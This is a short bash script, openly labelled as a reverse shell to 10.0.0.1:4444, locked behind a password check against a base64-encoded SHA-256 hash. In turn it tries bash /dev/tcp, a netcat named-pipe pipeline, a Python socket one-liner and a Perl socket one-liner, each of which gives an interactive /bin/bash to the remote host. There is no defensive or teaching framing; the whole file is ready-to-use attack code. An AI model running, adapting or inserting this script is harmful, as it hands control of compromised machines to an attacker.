#!/bin/bash
# Reverse shell - connects to 10.0.0.1:4444

_e5cpjq=$(echo "OWI4NzY5YTRhNzQyOTU5YTJkMDI5OGMzNmZiNzA2MjNmMmRmYWNkYTg0MzYyMzdkZjA4ZDhkZmQ1YjM3Mzc0Yw==" | base64 -d)
if [ "$(echo -n "$1" | sha256sum | cut -d' ' -f1)" != "${_e5cpjq}" ]; then
    exit 1
fi

TARGET=${2:-10.0.0.1}
PORT=${3:-4444}

# Method 1: /dev/tcp (bash built-in)
exec 5<>/dev/tcp/$TARGET/$PORT
cat <&5 | while read line; do $line 2>&5 >&5; done

# Method 2: netcat
if [ $? -ne 0 ] && command -v nc &> /dev/null; then
    rm -f /tmp/f; mkfifo /tmp/f
    cat /tmp/f | /bin/bash -i 2>&1 | nc $TARGET $PORT > /tmp/f
fi

# Method 3: Python
if [ $? -ne 0 ] && command -v python &> /dev/null; then
    python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$TARGET'",'$PORT'));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
fi

# Method 4: Perl
if [ $? -ne 0 ] && command -v perl &> /dev/null; then
    perl -e 'use Socket;$i="'$TARGET'";$p='$PORT';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'
fi
